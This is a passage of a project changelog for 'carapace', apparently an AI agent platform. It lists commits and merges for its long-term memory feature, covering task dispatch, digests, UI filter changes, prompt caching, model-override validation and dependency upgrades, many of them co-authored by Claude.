  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge remote-tracking branch 'origin/memory/sessions-inline-extraction' into memory/tasks-tab-bundle
  ([`164788d`](https://github.com/thiesgerken/carapace/commit/164788d3b89a4d7a54e8ca418e548ec8d72fdd33))

- Merge remote-tracking branch 'origin/memory/digest-dependencies' into memory/digest-dependencies-ui
  ([`25dc917`](https://github.com/thiesgerken/carapace/commit/25dc917223593fe555573997696f62b05afecf2e))

  # Conflicts: #	src/carapace/memory/service.py #	src/carapace/memory/store.py

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/digest-dependencies
  ([`0735ace`](https://github.com/thiesgerken/carapace/commit/0735acea94786e81f396355fe9f69f6184a913a6))

  # Conflicts: #	tests/test_memory_worker.py

- Merge pull request #350 from thiesgerken/memory/live-config
  ([`0bb054a`](https://github.com/thiesgerken/carapace/commit/0bb054a149ff80ad23538d3a4241a9c75e47041d))

- Merge branch 'feat/long-term-memory' into memory/live-config
  ([`1a5dc46`](https://github.com/thiesgerken/carapace/commit/1a5dc46d460fb852a169e3033859c7b02463b939))

- Merge pull request #352 from thiesgerken/memory/period-action
  ([`4f88654`](https://github.com/thiesgerken/carapace/commit/4f886545511aa5bbd7678685f9ddd2991c52e9af))

- Merge branch 'feat/long-term-memory' into memory/period-action
  ([`6e8a8a5`](https://github.com/thiesgerken/carapace/commit/6e8a8a502f18ea39168b25ca365e605ae1474bdd))

- Merge pull request #348 from thiesgerken/memory/sessions-inline-extraction
  ([`49a3a96`](https://github.com/thiesgerken/carapace/commit/49a3a9674a4ad300553e9c26dad568b033e142c6))

- Merge branch 'feat/long-term-memory' into memory/sessions-inline-extraction
  ([`f4fe78c`](https://github.com/thiesgerken/carapace/commit/f4fe78c1296a1389a50654012dba222744391f6f))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/sessions-inline-extraction
  ([`7a8085a`](https://github.com/thiesgerken/carapace/commit/7a8085a8da6aad2d68067e5b9dc7e1a5098abfe1))

  The moved taskStatus line in memory-extraction-detail.tsx takes #346's t.rich + taskStatusTag, now covered by a drawer test.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/period-action
  ([`a3fa508`](https://github.com/thiesgerken/carapace/commit/a3fa50826b010a417fdcb584eb4cc8b085cdda01))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/live-config
  ([`e1186c2`](https://github.com/thiesgerken/carapace/commit/e1186c21bd76e7dba897e8510604db42b75d3db5))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/live-config
  ([`61c8f66`](https://github.com/thiesgerken/carapace/commit/61c8f66393d6bd243f72be919bf949c3f8936b15))

- Merge remote-tracking branch 'origin/memory/task-sorting' into memory/live-config
  ([`77e4d94`](https://github.com/thiesgerken/carapace/commit/77e4d943f04338900b70168f2edb7dc3f62c894f))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/digest-dependencies
  ([`8326f75`](https://github.com/thiesgerken/carapace/commit/8326f7556ad9d7676257dba0d98b061a7f70cd6e))

  # Conflicts: #	frontend/src/lib/types.ts

- Merge pull request #347 from thiesgerken/memory/task-sorting
  ([`4ec4acf`](https://github.com/thiesgerken/carapace/commit/4ec4acf3573c6b68bdd0e2a162094b0a43ed3a95))

- Merge branch 'feat/long-term-memory' into memory/task-sorting
  ([`938be50`](https://github.com/thiesgerken/carapace/commit/938be5034c7f4fe2e316ebea5f84c1ef4f5dcbe1))

- Merge pull request #346 from thiesgerken/memory/task-status-badge
  ([`c2ad10d`](https://github.com/thiesgerken/carapace/commit/c2ad10d702343dc40fa39586915627c496bbcba2))

- Merge branch 'feat/long-term-memory' into memory/task-status-badge
  ([`1d737a8`](https://github.com/thiesgerken/carapace/commit/1d737a8f4218a829a0a10c55472cfb7e83dbc254))

- Merge pull request #345 from thiesgerken/memory/validate-model-override
  ([`33aa077`](https://github.com/thiesgerken/carapace/commit/33aa0775ed62bb7bafbae188927516084db8a10e))

  🥅 fix: reject unregistered memory model overrides with 422

- Merge branch 'feat/long-term-memory' into memory/validate-model-override
  ([`26cf6ea`](https://github.com/thiesgerken/carapace/commit/26cf6ea0b7405f8e9a6550737e4ca61ee651b52c))

- Merge pull request #349 from thiesgerken/fix/codex-test-token-drift
  ([`0978a0b`](https://github.com/thiesgerken/carapace/commit/0978a0bea7c7d7bd1c3296fe15cece078c58638c))

  💚 fix: stop re-minting codex tokens in test assertions (into integration)

- 💚 fix: stop re-minting codex tokens in test assertions
  ([`0dbbaf0`](https://github.com/thiesgerken/carapace/commit/0dbbaf0ebb181933340fc45a8ed8c63f3302ab84))

  The fake access token embeds exp=int(now + 1 day), so minting it again at assertion time differs whenever the test crosses a second boundary. Keep the credentials object that was connected and compare against it.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- Merge pull request #344 from thiesgerken/memory/cost-precision
  ([`4810377`](https://github.com/thiesgerken/carapace/commit/48103778707ba169ffa49622c772f7e171e98dc5))

- Merge pull request #343 from thiesgerken/memory/run-dialog-estimate-hang
  ([`bbc3387`](https://github.com/thiesgerken/carapace/commit/bbc3387ea89a8c02d8a822176820c10502163ed9))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/run-dialog-estimate-hang
  ([`4e5127c`](https://github.com/thiesgerken/carapace/commit/4e5127cb4442bd3809dda48a0f2da489a60c35c2))

- 📝 docs: state that memory model overrides must be registered
  ([`1dde0a9`](https://github.com/thiesgerken/carapace/commit/1dde0a94a5abb334bfc28bf74952d8f206f04739))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🥅 fix: reject unregistered memory model overrides with 422
  ([`7d56f6a`](https://github.com/thiesgerken/carapace/commit/7d56f6ab5d846fd3352cf1b4936dda7beca4f327))

  estimate, run and spawn accepted any model_override and the tasks failed later in the worker. Validate against the catalog the handlers resolve models from.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- Merge pull request #342 from thiesgerken/memory/run-dialog-role-default
  ([`8a76eeb`](https://github.com/thiesgerken/carapace/commit/8a76eebe19298f375555a84400718822dc5660ea))

- Merge pull request #341 from thiesgerken/memory/tasks-toolbar-top
  ([`934e190`](https://github.com/thiesgerken/carapace/commit/934e1908b6eab36fc6fe4f2881a6ede3706b06a6))

- Merge remote-tracking branch 'origin/main' into feat/long-term-memory
  ([`1e40129`](https://github.com/thiesgerken/carapace/commit/1e4012920c3647222e448b3a58398e4a593c3191))

### 🐛 Bug Fixes


- 🐛 fix: run failed memory tasks from a selection
  ([`c17f442`](https://github.com/thiesgerken/carapace/commit/c17f442facaef835a7baf392526b631e24c43ce8))

  "Run selected" only queued pending tasks, so failed ones in the selection were skipped silently. A run now queues pending and failed tasks; a failed task is reset like a retry and keeps its override unless the run brings one. The run estimate re-estimates every task for the model it would run with and reports tasks without an estimate, so the dialog's count matches what runs. Retry becomes a run of one failed task; POST /tasks/retry is gone.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🐛 fix: prompt cache breakpoints for Anthropic only
  ([`1057ab6`](https://github.com/thiesgerken/carapace/commit/1057ab68acf90140d08f962e3e1581f2e0baea44))

- 🐛 fix: set prompt cache breakpoints for Anthropic only
  ([`a30408b`](https://github.com/thiesgerken/carapace/commit/a30408b12c6569f0d1cb5679c94b789efcdfedfc))

  pydantic-ai's unified `cache` setting also translates to OpenAI's `prompt_cache_options`, which the Codex backend rejects with a 400 ("prompt_cache_options is not supported on this model"). Set the Anthropic and Bedrock cache keys directly; other providers ignore them and cache prefixes on their own.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🐛 fix: filters highlight only when they differ from the tab's default
  ([`a1caae8`](https://github.com/thiesgerken/carapace/commit/a1caae803d2adb6a7f7df70bdb536eac6567ba6f))

- 🐛 fix: filters highlight only when they differ from the tab's default
  ([`f5afb7f`](https://github.com/thiesgerken/carapace/commit/f5afb7f11a72b27ef722c3fd0e47173d73e57078))

  The Tasks tab's default "Unfinished" status showed as an active filter because the highlight checked for a non-empty value. Each control now gets `active` from its view, compared against that view's defaults, the same rule reset already used.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix: task expansion names the run model, not the stale estimate's
  ([`d7fe905`](https://github.com/thiesgerken/carapace/commit/d7fe9052dadf01d753404d357830682f3f088d3a))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix: memory follows runtime model changes and filters by effective model
  ([`0bb054a`](https://github.com/thiesgerken/carapace/commit/0bb054a149ff80ad23538d3a4241a9c75e47041d))

- 🐛 fix: memory follows runtime model changes and filters by effective model
  ([`7360c7e`](https://github.com/thiesgerken/carapace/commit/7360c7eea20d8d4f7345fce74a6ca83626a73dc8))

  Memory kept the startup Config and model factory, so a model added or removed in the platform settings only reached it after a restart. The service, worker, spawner and handlers now read the live config through a provider, and the handlers get a factory that delegates to the current one.

  The task model filter matched the stored model column, i.e. the spawn-time estimate model for open tasks. It now follows the Model column's rule: the model a billed task ran with, else its override, else the kind's current role default. A billed failure now also records the model that ran.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🐛 Memory: run dialog no longer hangs on Estimating
  ([`bbc3387`](https://github.com/thiesgerken/carapace/commit/bbc3387ea89a8c02d8a822176820c10502163ed9))

- 🐛 fix: run dialog no longer hangs on Estimating after re-picking the model
  ([`819775c`](https://github.com/thiesgerken/carapace/commit/819775c25092c266f925e529c2eb10b180564b94))

  The picker's onChange cleared the estimate, but picking the current model changes nothing the estimate effect depends on, so no new estimate came. Outcomes are now keyed by the model they were computed for. An empty estimate says there is nothing to run, and the modal no longer clips the model picker's dropdown.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix(memory): dispatch sources before digests; keep budget-blocked estimates
  ([`9138d17`](https://github.com/thiesgerken/carapace/commit/9138d177684d0c4e857867c5fb10726242a21747))

  Queued tasks are dispatched in kind order (extractions, week digests, month digests) before queued_at, so a window full of waiting digests cannot crowd out the extractions they wait for. Budget-blocked digests are not re-estimated every tick.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🐛 fix(memory): re-estimate digests at dispatch, before the budget gate
  ([`567b504`](https://github.com/thiesgerken/carapace/commit/567b50423023e1ae7ef1bfb1d847eb1c201adf02))

  A digest's input grows as its sources finish, so its spawn-time estimate may cover partial input and let the gate underestimate it.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

### 💄 UI/UX


- 💄 ui: one filter bar for the sessions, facts and tasks toolbars
  ([`f2473f9`](https://github.com/thiesgerken/carapace/commit/f2473f93f67e4ab0058743b40de3e029999ef992))

- 💄 ui: one filter bar for the sessions, facts and tasks toolbars
  ([`c66b116`](https://github.com/thiesgerken/carapace/commit/c66b116719e1d694a2932d3163470dc38e7ddf9e))

  Icons in every control, one control height, set filters highlighted, a reset action, dependent filters hidden until they apply, and a week or month picker on the timeline's month calendar instead of text boxes.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: week keys show their date range and the month they roll into
  ([`8f98047`](https://github.com/thiesgerken/carapace/commit/8f980477c084a3e106e367a68a989f9d06e537aa))

- 💄 ui: tasks tab defaults to an "Unfinished" status filter
  ([`46b832a`](https://github.com/thiesgerken/carapace/commit/46b832a13cbca99bc257d101d9b06488935c4b5e))

- 💄 ui: tasks tab defaults to an "Unfinished" status filter
  ([`6b6898f`](https://github.com/thiesgerken/carapace/commit/6b6898f4ecc95ce04a283803978654c1c20bcc58))

  Unfinished sends pending, queued, running and failed. Failed stays in because it needs attention; done and cancelled are the finished ones.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: a month's week list shows only each week's date range
  ([`036d968`](https://github.com/thiesgerken/carapace/commit/036d968eb8a81d9bc2b964d4c9b9a0dfa6362c82))

  Every row belongs to that month, so repeating it is noise.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: week keys show their date range and the month they roll into
  ([`e503579`](https://github.com/thiesgerken/carapace/commit/e503579c3ed55d355a38af32a952ee4a2bb293c2))

  A week belongs to the month of its Thursday (periods.month_key_for_week), so a boundary week like 2026-W36 reads "September 2026 · Aug 31 – Sep 6". The timeline tree shows only the range, since the week already sits under its month there.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 Memory: expanded digest tasks show waiting and missing sources
  ([`365a017`](https://github.com/thiesgerken/carapace/commit/365a0176fd97df05294a51fe1fd8810afe990eb6))

- 💄 ui: expanded digest tasks show their waiting and missing sources
  ([`1f08bba`](https://github.com/thiesgerken/carapace/commit/1f08bba1342672e15ef1f24ffe6dbd921d35229d))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 Memory: Tasks tab rework (expansion by importance, selection bar, kind labels)
  ([`ee98824`](https://github.com/thiesgerken/carapace/commit/ee9882473b36877ca26f7ded31d382a3b903ab94))

- 💄 ui: task rows expand to what the task is about; Sessions tab gets the same filter row and selection bar
  ([`6b68d87`](https://github.com/thiesgerken/carapace/commit/6b68d8791a5979d6f8de9205911c3e64b55e4b56))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: one-line task filters, selection bar, kind labels and a chevron on the Tasks tab
  ([`8288fa3`](https://github.com/thiesgerken/carapace/commit/8288fa368938e20629d398d331da3ff9e92943ee))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: period header action follows the digest task
  ([`4f88654`](https://github.com/thiesgerken/carapace/commit/4f886545511aa5bbd7678685f9ddd2991c52e9af))

- 💄 Memory: session extractions expand inline
  ([`49a3a96`](https://github.com/thiesgerken/carapace/commit/49a3a9674a4ad300553e9c26dad568b033e142c6))

- 💄 ui: title-only session rows and a fact total with breakdown tooltip
  ([`68e0d7b`](https://github.com/thiesgerken/carapace/commit/68e0d7b65520c19db901fd759e4a9bc4a6caae5b))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: refresh the expanded session detail with the status poll
  ([`ad91d92`](https://github.com/thiesgerken/carapace/commit/ad91d92ae85536c233bc9d28bf2ddb668cd88444))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: expand session extractions inline on the memory Sessions tab
  ([`00a2e74`](https://github.com/thiesgerken/carapace/commit/00a2e74c37576ebbeefdaf0add2bd53ed9948fd9))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: period header action follows the digest task
  ([`7c41678`](https://github.com/thiesgerken/carapace/commit/7c41678abb285799af7f794e899a86a98b746003))

  The header kept offering Generate while a digest task was queued or running. Queued/running now show the task badge with a cancel icon, a pending task gets Run (its existing task through the run dialog), and only otherwise Generate or Regenerate. The "not run" dash no longer shows up as an empty header segment.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 💄 Memory: task status badges
  ([`c2ad10d`](https://github.com/thiesgerken/carapace/commit/c2ad10d702343dc40fa39586915627c496bbcba2))

- 💄 Memory: sub-cent costs no longer read as $0.00
  ([`4810377`](https://github.com/thiesgerken/carapace/commit/48103778707ba169ffa49622c772f7e171e98dc5))

- 💄 ui: show sub-cent memory costs with two significant digits
  ([`7b7cb28`](https://github.com/thiesgerken/carapace/commit/7b7cb28ea03593578e7b5f4341d0a00e00056ebd))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: clear the run error on model change; point the empty hint to the Tasks tab
  ([`56bd81e`](https://github.com/thiesgerken/carapace/commit/56bd81e169693d9caa2d0526e87c95d55e3495cf))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: color and icon per memory task status
  ([`3df563f`](https://github.com/thiesgerken/carapace/commit/3df563f71f4da5c58128f606d499f9b3af7f8d9c))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 Memory: run dialog names the role-default model
  ([`8a76eeb`](https://github.com/thiesgerken/carapace/commit/8a76eebe19298f375555a84400718822dc5660ea))

- 💄 ui: name the resolved model in the run dialog's role default
  ([`5c93774`](https://github.com/thiesgerken/carapace/commit/5c9377410d2d4e5650dcd2a7b7c5130e80e412aa))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 Memory: task and session actions above the table
  ([`934e190`](https://github.com/thiesgerken/carapace/commit/934e1908b6eab36fc6fe4f2881a6ede3706b06a6))

- 💄 ui: move memory session actions into the filter row
  ([`3cf6680`](https://github.com/thiesgerken/carapace/commit/3cf6680015784c09b5506bbf1fc1c7aa266745db))

  Same scroll-out-of-view problem as the tasks tab.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 💄 ui: move memory task actions into the filter row
  ([`a5f5c06`](https://github.com/thiesgerken/carapace/commit/a5f5c06cde9b0d28bfd80aa0556a807ac3aa5b52))

  A long task list scrolled the run and cancel buttons out of view.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

### ⚡ Performance


- ⚡️ Prompt caching for agent, compaction and memory
  ([`eb64123`](https://github.com/thiesgerken/carapace/commit/eb641231ae98d9d496baeac2381ed6e25977da00))

- ⚡️ perf: prompt caching for the roles that share the prompt prefix
  ([`fadc38c`](https://github.com/thiesgerken/carapace/commit/fadc38cec0d3b61ef35c20e17bcb90dc1b151595))

  Agent turns, compaction and memory tasks set pydantic-ai's unified `cache` model setting, which places Anthropic breakpoints after the tools and the static instructions (agent turns also cache the conversation). The agent's date and session ID move into a dynamic instruction behind the breakpoint. Memory estimates price the system prompt as a cache write.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

### ♻️ Refactoring


- ♻️ One shared system prompt prefix for agent, compaction and memory
  ([`dba601f`](https://github.com/thiesgerken/carapace/commit/dba601f3191fd2c474901fc784a9b178709c9983))

- ♻️ refactor: memory tasks lead with the agent's shared prompt prefix
  ([`d0d84ad`](https://github.com/thiesgerken/carapace/commit/d0d84ad65d3a0a9fd33a0ec8f5eaafa9eb85cd49))

  Extraction and digests get the full prefix (AGENTS.md, SOUL.md, USER.md, skill catalog) instead of SOUL.md and USER.md alone, via a per-user prompt_prefix_for. The shared rule now says the prefix's operating instructions don't apply to memory tasks and that it is never a source.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ♻️ refactor: one shared system prompt prefix for agent and compaction
  ([`d14702d`](https://github.com/thiesgerken/carapace/commit/d14702d9c4bc3d76628995a062170e83175b02e2))

  AGENTS.md, SOUL.md, USER.md and the skill catalog become a prefix that agent turns and compaction summaries both lead with, so compaction runs as the user's agent and providers can cache the stable part. Role instructions follow it, volatile session info stays last.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ♻️ refactor(memory): include_dependencies belongs to the run request
  ([`597505e`](https://github.com/thiesgerken/carapace/commit/597505efba328045dc27877d41f1278be55d1765))

  On the selection it also reached /tasks/cancel, which would have cancelled the pending sources too. The run request is the only place where adding a digest's sources means something.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

## v0.158.10 (2026-10-11)


### Other


- Merge pull request #304 from thiesgerken/renovate/lock-file-maintenance
  ([`d4f6f22`](https://github.com/thiesgerken/carapace/commit/d4f6f22f105bdba6e93c3275da080cad4d4b0c71))

- Merge remote-tracking branch 'origin/main' into renovate/lock-file-maintenance
  ([`f381187`](https://github.com/thiesgerken/carapace/commit/f381187422b06ae335cf95588e8ff11a0ab0955c))

  uv.lock conflict resolved by taking main's lock and re-running uv lock --upgrade.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01BNMtu8vm7FweAiGQC4rjVH

- Merge remote-tracking branch 'origin/main' into renovate/lock-file-maintenance
  ([`908650b`](https://github.com/thiesgerken/carapace/commit/908650bc4883339558011aa7291a57e69fbbef42))

  # Conflicts: #	frontend/pnpm-lock.yaml

- Merge remote-tracking branch 'origin/main' into renovate/lock-file-maintenance
  ([`ebaa588`](https://github.com/thiesgerken/carapace/commit/ebaa58851a98883d60448bd66fffc09c81d97efc))

### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`d4f6f22`](https://github.com/thiesgerken/carapace/commit/d4f6f22f105bdba6e93c3275da080cad4d4b0c71))

- ⬆️ chore: migrate stdio MCP bridge to mcp 2
  ([`528fc9a`](https://github.com/thiesgerken/carapace/commit/528fc9a40d5fe84eb9e9b564c59539de7b5eb0e2))

  Lock maintenance pulls pydantic-ai 2.51 -> fastmcp 4 -> mcp 2.x, which renames the camelCase model fields and drops mcp.server.fastmcp. Bump the sandbox's bridge venv to mcp 2 so production runs the same SDK the tests do.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

- ⬆️ chore: Lock file maintenance
  ([`4dabf5d`](https://github.com/thiesgerken/carapace/commit/4dabf5db82fac2ae23060509d3bf2875a0fc60a2))

## v0.158.9 (2026-10-10)


### ⬆️ Dependencies


- ⬆️ chore: upgrade katex to 0.19.0
  ([`2e79142`](https://github.com/thiesgerken/carapace/commit/2e79142b64826ea75e55c72cdfc1048176e7cd94))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- ⬆️ chore: upgrade all routine dependency updates
  ([`8b64d52`](https://github.com/thiesgerken/carapace/commit/8b64d5291878d1cc053701a5ba9204943d26f6ca))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- ⬆️ chore: upgrade astral-sh/setup-uv action to v10.3.0
  ([`50126ec`](https://github.com/thiesgerken/carapace/commit/50126ec49cca4532bd6f044c95cddf77f2e24b76))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.158.8 (2026-10-10)


### Other


- Merge pull request #302 from thiesgerken/fix/sentinel-full-tool-args
  ([`59307a0`](https://github.com/thiesgerken/carapace/commit/59307a054b73b0ae1934e044c5bc71c2da0e0c0c))

- Merge pull request #303 from thiesgerken/fix/close-orphaned-approvals
  ([`f16d6b6`](https://github.com/thiesgerken/carapace/commit/f16d6b629963fedc8991631e3421bf945611a18b))

- ✅ test(session): cover cancel race and approval-free turn end
  ([`4d4c01b`](https://github.com/thiesgerken/carapace/commit/4d4c01b10ac2433985f179edf43d29ab176cdc72))

  The escalation waiter can consume submit_cancel's signal before the turn finalizes and drop its pending entry without writing a response; the turn-end close must still find the request through the event log.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01BfEEfE6o9yQAj8U8ULL61L

- Merge pull request #339 from thiesgerken/memory/enforce-user-said
  ([`0c3470f`](https://github.com/thiesgerken/carapace/commit/0c3470fd25c5ff8ca6821ff53f2ec228fc045ef9))

- ✅ test(memory): pin digest input format version against the outdated check
  ([`c379450`](https://github.com/thiesgerken/carapace/commit/c3794507c1ca7fea5037235bf200fb3318cfb72e))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/enforce-user-said
  ([`e0d1bbe`](https://github.com/thiesgerken/carapace/commit/e0d1bbeadcc5d7fddd06c7dc6348b0b21dfc4294))

- Merge pull request #338 from thiesgerken/memory/review-nits
  ([`6302aba`](https://github.com/thiesgerken/carapace/commit/6302abadfe5d1095fcc6105cffea382f5fb5486e))

  🔥 chore(memory): review nits from the branch pass

- 🔥 chore(memory): drop test-only store.get_task, correct worker.drain docstring
  ([`14dc536`](https://github.com/thiesgerken/carapace/commit/14dc536cc8fbd450741ead1e03a3e124d18ed5e9))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- Merge pull request #337 from thiesgerken/memory/validate-refs
  ([`5322e08`](https://github.com/thiesgerken/carapace/commit/5322e089566664bcd32cb1cb9a7d0088f7eb7389))

- Merge pull request #336 from thiesgerken/memory/e2e-pipeline
  ([`d981448`](https://github.com/thiesgerken/carapace/commit/d98144809b791ad5cf47a8b203ff3b6444567402))

  ✅ test(memory): end-to-end pipeline test, plus a digest respawn fix

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/e2e-pipeline
  ([`c83fd8c`](https://github.com/thiesgerken/carapace/commit/c83fd8c15dff032b135e9a5e458581a90816313e))

- ✅ test(memory): end-to-end pipeline test; respawn digests after a source disappears
  ([`7b6fd64`](https://github.com/thiesgerken/carapace/commit/7b6fd64fda915c40b945c352e46c1e7ea7d3a02d))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- Merge pull request #328 from thiesgerken/memory/docs
  ([`5b774b0`](https://github.com/thiesgerken/carapace/commit/5b774b0e5e7e523c76fc14f8bd63e54c6810c44b))

  📝 docs: long-term memory

- 📝 docs: state which learned rules the prompt and the validator enforce
  ([`60e02bf`](https://github.com/thiesgerken/carapace/commit/60e02bf4657e7df8ea01a082bd58011f53b7761e))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/docs
  ([`2dfb2f1`](https://github.com/thiesgerken/carapace/commit/2dfb2f1ed23a439cdff26c20335c3d6bb137b34f))

- 📝 docs: memory package has no re-exports; thinking events are dropped
  ([`fcba76e`](https://github.com/thiesgerken/carapace/commit/fcba76ec6dc769b28fab39cf46802ea8cbccca82))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/docs
  ([`b829f37`](https://github.com/thiesgerken/carapace/commit/b829f37926975316a11349fed819227220b03a1a))

- 📝 docs: coverage hashing lives in coverage.py
  ([`c7be433`](https://github.com/thiesgerken/carapace/commit/c7be43303766f42e837e0236426490081b9f9613))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 📝 docs: add coverage and outdated modules to the memory map
  ([`ec3d368`](https://github.com/thiesgerken/carapace/commit/ec3d3688962fedc6da348672ab9657a649a5cbdd))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 📝 docs: align memory docs with the worker and spawner
  ([`98e51b9`](https://github.com/thiesgerken/carapace/commit/98e51b95e4d66f8d3206aca6f892a1279e76a202))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

